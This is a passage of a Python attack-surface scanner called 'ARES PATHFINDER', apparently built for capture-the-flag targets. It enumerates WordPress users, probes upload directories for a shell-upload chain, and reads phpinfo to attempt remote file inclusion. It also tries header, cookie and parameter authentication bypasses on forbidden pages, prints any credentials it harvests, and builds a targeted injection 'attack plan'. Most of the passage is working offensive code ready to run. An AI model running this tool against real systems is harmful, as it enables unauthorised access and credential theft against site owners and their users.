        status, body, headers = _get(target + f'/?author={i}', timeout=timeout)
        location = headers.get('Location', '')
        if status in (301, 302) and '/author/' in location:
            author_slug = location.rstrip('/').split('/')[-1]
            surface.wp_findings.append({
                'type': 'author_enum', 'id': i, 'slug': author_slug,
            })


def _test_upload_chain(target: str, surface: AttackSurface, timeout: int = 5):
    """Test upload chain: .htaccess override + shell.inc upload."""
    upload_dirs = ['/wp-content/uploads/', '/uploads/', '/files/', '/media/', '/images/']
    for upload_dir in upload_dirs:
        # Check if upload dir exists and is listable
        status, body, _ = _get(target + upload_dir, timeout=timeout)
        if status in (200, 403):
            # Try to detect if .htaccess can be placed (via upload endpoints if available)
            surface.upload_chain_hits.append({
                'type': 'upload_dir_found', 'path': upload_dir, 'status': status,
                'listable': status == 200,
            })

    # Check for existing upload endpoints
    for ep in surface.endpoints:
        if ep.vuln_class == 'upload' or 'upload' in ep.path.lower():
            surface.upload_chain_hits.append({
                'type': 'upload_endpoint', 'path': ep.path, 'status': ep.status,
            })


def _test_rfi_via_phpinfo(target: str, surface: AttackSurface, timeout: int = 5):
    """Check phpinfo for allow_url_include and test RFI."""
    phpinfo_paths = ['/phpinfo.php', '/info.php', '/test.php', '/php_info.php', '/?phpinfo=1']
    for path in phpinfo_paths:
        status, body, _ = _get(target + path, timeout=timeout)
        if status == 200 and 'phpinfo()' in body.lower() or 'PHP Version' in body:
            surface.phpinfo_data['found'] = True
            surface.phpinfo_data['path'] = path

            # Extract key settings
            allow_url_include = 'allow_url_include' in body
            if allow_url_include:
                # Check if it's On
                match = re.search(r'allow_url_include.*?<td[^>]*>(On|Off)', body, re.DOTALL)
                if match:
                    val = match.group(1)
                    surface.phpinfo_data['allow_url_include'] = val
                    if val == 'On':
                        surface.rfi_candidates.append({
                            'type': 'phpinfo_allow_url_include',
                            'path': path,
                            'note': 'allow_url_include is ON — RFI possible on LFI endpoints',
                        })
                        # Try RFI on all discovered LFI endpoints
                        lfi_eps = [ep for ep in surface.endpoints if ep.vuln_class == 'lfi']
                        for ep in lfi_eps:
                            for param in ep.all_params()[:3]:
                                rfi_url = f"{target}{ep.path}?{param}=http://127.0.0.1/"
                                s, b, _ = _get(rfi_url, timeout=timeout)
                                if s == 200 and len(b) > 50:
                                    surface.rfi_candidates.append({
                                        'type': 'rfi_hit', 'path': ep.path,
                                        'param': param, 'status': s,
                                        'evidence': b[:200],
                                    })

            # Extract other useful info
            for setting in ('disable_functions', 'open_basedir', 'document_root',
                           'DOCUMENT_ROOT', 'SERVER_SOFTWARE'):
                match = re.search(rf'{setting}.*?<td[^>]*>([^<]+)', body, re.DOTALL)
                if match:
                    surface.phpinfo_data[setting] = match.group(1).strip()

            break  # Found phpinfo, no need to check more paths


def _test_auth_bypass_on_403(target: str, surface: AttackSurface, timeout: int = 5):
    """Try cookie/header/param auth bypasses on ALL 403 endpoints (not just admin class)."""
    forbidden_eps = [ep for ep in surface.endpoints if ep.status == 403]
    for ep in forbidden_eps:
        # Try header bypasses
        for bypass_headers in AUTH_BYPASS_HEADERS:
            status, body, _ = _get(target + ep.path, headers=bypass_headers, timeout=timeout)
            if status == 200:
                surface.admin_bypasses.append({
                    'path': ep.path, 'headers': bypass_headers,
                    'body_preview': body[:200],
                    'original_class': ep.vuln_class,
                })
                for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                    surface.flags.append(m.group(0))
                break

        # Try GET param bypasses
        for param_str in AUTH_BYPASS_PARAMS:
            url = f"{target}{ep.path}?{param_str}"
            status, body, _ = _get(url, timeout=timeout)
            if status == 200:
                surface.admin_bypasses.append({
                    'path': ep.path, 'method': 'GET-param',
                    'param': param_str, 'body_preview': body[:200],
                })
                for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                    surface.flags.append(m.group(0))
                break

        # Try Cookie bypasses (individual)
        for cookie in AUTH_BYPASS_COOKIES:
            status, body, _ = _get(target + ep.path, headers={'Cookie': cookie}, timeout=timeout)
            if status == 200:
                surface.admin_bypasses.append({
                    'path': ep.path, 'method': 'Cookie',
                    'cookie': cookie, 'body_preview': body[:200],
                })
                for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                    surface.flags.append(m.group(0))
                break


def scan(target: str, timeout: int = 5) -> AttackSurface:
    """Full attack surface discovery."""
    target = target.rstrip('/')
    surface = AttackSurface(target=target)
    start = time.time()

    # Phase 1: Fingerprint
    surface.tech_stack = fingerprint(target)

    # Phase 2: Crawl homepage for paths and params
    status, body, _ = _get(target + '/')
    crawled_paths = discover_paths_from_html(body)
    crawled_params = discover_params_from_html(body)

    # Phase 3: Probe known vulnerable paths (original + new categories)
    all_path_sets = [
        ('cmdi', CMDI_PATHS),
        ('sqli', SQLI_PATHS),
        ('lfi', LFI_PATHS),
        ('ssti', SSTI_PATHS),
        ('ssrf', SSRF_PATHS),
        ('admin', ADMIN_PATHS),
        ('yaml_deser', YAML_DESER_PATHS),
        ('jwt_auth', JWT_BYPASS_PATHS),
        ('expr_inject', EXPRESSION_INJECTION_PATHS),
        ('nodejs', NODEJS_PATHS),
        ('wordpress', WORDPRESS_PATHS),
        ('upload', UPLOAD_PATHS),
    ]

    for vuln_class, path_set in all_path_sets:
        for path, params in path_set:
            url = target + path
            status, body, headers = _get(url, timeout=timeout)
            if status in (200, 301, 302, 403, 405, 500):
                ep = Endpoint(
                    path=path, status=status, params=params,
                    vuln_class=vuln_class,
                    body_preview=body[:200],
                    headers=headers,
                )
                ep.discovered_params = discover_params_from_html(body)
                surface.endpoints.append(ep)

    # Add crawled paths that aren't already discovered
    known = {ep.path for ep in surface.endpoints}
    for path in crawled_paths:
        if path not in known:
            status, body, headers = _get(target + path, timeout=timeout)
            if status in (200, 301, 302, 403, 500):
                ep = Endpoint(
                    path=path, status=status,
                    params=discover_params_from_html(body),
                    vuln_class='unknown',
                    body_preview=body[:200],
                )
                surface.endpoints.append(ep)

    # Phase 4: Check hidden/debug paths
    for path in HIDDEN_PATHS:
        status, body, _ = _get(target + path, timeout=3)
        if status == 200 and len(body) > 10:
            surface.hidden_files.append({
                'path': path, 'status': status, 'size': len(body),
                'preview': body[:100],
            })
            # Check for flags
            for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                surface.flags.append(m.group(0))

    # Phase 5: Auth bypass on ALL 403 pages (expanded — cookies, headers, params)
    _test_auth_bypass_on_403(target, surface, timeout)

    # Phase 6: YAML deserialization testing
    _test_yaml_deserialization(target, surface, timeout)

    # Phase 7: JWT alg:none bypass testing
    _test_jwt_bypass(target, surface, timeout)

    # Phase 8: Expression injection (Log4j / SpEL / SSTI variants)
    _test_expression_injection(target, surface, timeout)

    # Phase 9: Node.js deserialization + prototype pollution
    _test_nodejs_attacks(target, surface, timeout)

    # Phase 10: WordPress-specific attack chains
    _test_wordpress(target, surface, timeout)

    # Phase 11: Upload chain detection (.htaccess + shell.inc)
    _test_upload_chain(target, surface, timeout)

    # Phase 12: RFI detection via phpinfo
    _test_rfi_via_phpinfo(target, surface, timeout)

    surface.scan_time = time.time() - start
    return surface


def classify_and_route(surface: AttackSurface) -> list[dict]:
    """Build a targeted attack plan from the discovered surface.

    Returns a list of {endpoint, param, vuln_class, payloads_to_try} dicts
    that tell the exploit tester exactly where to aim.
    """
    plan = []

    for ep in surface.endpoints:
        if ep.status not in (200, 301, 302, 500):
            continue

        for param in ep.all_params():
            entry = {
                'path': ep.path,
                'param': param,
                'vuln_class': ep.vuln_class,
                'status': ep.status,
            }
            plan.append(entry)

    # Deduplicate
    seen = set()
    unique = []
    for p in plan:
        key = (p['path'], p['param'], p['vuln_class'])
        if key not in seen:
            seen.add(key)
            unique.append(p)

    return unique


def print_surface(surface: AttackSurface):
    """Print a human-readable attack surface report."""
    print(f'\n{"="*70}')
    print(f'  ARES PATHFINDER — ATTACK SURFACE REPORT')
    print(f'{"="*70}')
    print(f'  Target: {surface.target}')
    print(f'  Scan time: {surface.scan_time:.1f}s')
    print()

    # Tech stack
    stack = surface.tech_stack
    active = [k for k, v in stack.items() if v and v is not True and k not in ('php','asp','java','node','python','wordpress','jinja','apache','nginx')]
    techs = [k for k, v in stack.items() if v is True]
    print(f'  Tech stack: {", ".join(techs) if techs else "unknown"}')
    if stack.get('server'):
        print(f'  Server: {stack["server"]}')
    if stack.get('powered_by'):
        print(f'  Powered by: {stack["powered_by"]}')
    print()

    # Endpoints by vuln class
    by_class = {}
    for ep in surface.endpoints:
        by_class.setdefault(ep.vuln_class, []).append(ep)

    for vc, eps in sorted(by_class.items()):
        print(f'  [{vc.upper()}] {len(eps)} endpoints:')
        for ep in eps[:10]:
            params = ', '.join(ep.all_params()[:5])
            print(f'    [{ep.status}] {ep.path} -> params: {params}')
        if len(eps) > 10:
            print(f'    ... and {len(eps)-10} more')
        print()

    # Hidden files
    if surface.hidden_files:
        print(f'  HIDDEN FILES FOUND: {len(surface.hidden_files)}')
        for f in surface.hidden_files[:10]:
            print(f'    [{f["status"]}] {f["path"]} ({f["size"]}b)')
        if len(surface.hidden_files) > 10:
            print(f'    ... and {len(surface.hidden_files)-10} more')
        print()

    # Admin bypasses
    if surface.admin_bypasses:
        print(f'  AUTH BYPASSES: {len(surface.admin_bypasses)}')
        for b in surface.admin_bypasses:
            if 'headers' in b:
                hdr = list(b['headers'].keys())[0]
                print(f'    {b["path"]} via {hdr}: {b["headers"][hdr]}')
            elif 'method' in b:
                detail = b.get('param', b.get('cookie', ''))
                print(f'    {b["path"]} via {b["method"]}: {detail}')
        print()

    # YAML deserialization hits
    if surface.yaml_deser_hits:
        print(f'  YAML DESERIALIZATION HITS: {len(surface.yaml_deser_hits)}')
        for h in surface.yaml_deser_hits:
            print(f'    {h["path"]} [{h.get("method","")}] -> {h.get("evidence","")[:80]}')
        print()

    # JWT bypass hits
    if surface.jwt_bypass_hits:
        print(f'  JWT ALG:NONE BYPASS HITS: {len(surface.jwt_bypass_hits)}')
        for h in surface.jwt_bypass_hits:
            print(f'    {h["path"]} [{h.get("method","")}] -> status {h["status"]}')
        print()

    # Expression injection hits
    if surface.expression_hits:
        print(f'  EXPRESSION INJECTION HITS: {len(surface.expression_hits)}')
        for h in surface.expression_hits:
            print(f'    {h["path"]} [{h.get("method","")}] payload={h.get("payload","")[:40]}')
        print()

    # Node.js hits
    if surface.nodejs_hits:
        print(f'  NODE.JS EXPLOIT HITS: {len(surface.nodejs_hits)}')
        for h in surface.nodejs_hits:
            ptype = h.get('type', 'deserialization')
            print(f'    {h["path"]} [{ptype}] -> status {h["status"]}')
        print()

    # WordPress findings
    if surface.wp_findings:
        print(f'  WORDPRESS FINDINGS: {len(surface.wp_findings)}')
        for f in surface.wp_findings:
            if f['type'] == 'default_creds':
                print(f'    CREDS: {f["username"]}:{f["password"]} -- LOGIN SUCCESS')
            elif f['type'] == 'xmlrpc_login':
                print(f'    XMLRPC CREDS: {f["username"]}:{f["password"]}')
            elif f['type'] == 'user_enum':
                print(f'    USER ENUM [{f["path"]}]: {", ".join(f["users"])}')
            elif f['type'] == 'xmlrpc_methods':
                print(f'    XMLRPC: {f["count"]} methods available')
            elif f['type'] == 'author_enum':
                print(f'    AUTHOR #{f["id"]}: {f["slug"]}')
            elif f['type'] == 'debug_log_exposed':
                print(f'    DEBUG LOG: {f["size"]} bytes exposed')
            else:
                print(f'    {f["type"]}: {json.dumps({k:v for k,v in f.items() if k != "type"})[:80]}')
        print()

    # Credential hits
    if surface.credential_hits:
        print(f'  CREDENTIAL HITS: {len(surface.credential_hits)}')
        for c in surface.credential_hits:
            print(f'    {c["path"]} -> {c.get("username","?")}:{c.get("password","?")}')
        print()

    # Upload chain
    if surface.upload_chain_hits:
        print(f'  UPLOAD CHAIN: {len(surface.upload_chain_hits)}')
        for h in surface.upload_chain_hits:
            print(f'    [{h["type"]}] {h["path"]} (status {h["status"]})')
        print()

    # RFI candidates
    if surface.rfi_candidates:
        print(f'  RFI CANDIDATES: {len(surface.rfi_candidates)}')
        for r in surface.rfi_candidates:
            print(f'    [{r["type"]}] {r.get("path","")} {r.get("note","")}')
        print()

    # phpinfo data
    if surface.phpinfo_data:
        print(f'  PHPINFO DATA:')
        for k, v in surface.phpinfo_data.items():
            print(f'    {k}: {v}')
        print()

    # Flags
    if surface.flags:
        print(f'  FLAGS CAPTURED:')
        for f in set(surface.flags):
            print(f'    {f}')
        print()

    # Attack plan
    plan = classify_and_route(surface)
    print(f'  ATTACK PLAN: {len(plan)} targeted injection points')
    for p in plan[:25]:
        print(f'    {p["vuln_class"]:12s} -> {p["path"]}?{p["param"]}=')
    if len(plan) > 25:
        print(f'    ... and {len(plan)-25} more')
    print(f'{"="*70}')

    return plan


# ═══════════════════════════════════════════════════════════════
#  CLI
# ═══════════════════════════════════════════════════════════════

if __name__ == '__main__':
    import sys
    target = sys.argv[1] if len(sys.argv) > 1 else 'http://localhost:9090'
    surface = scan(target)
    plan = print_surface(surface)
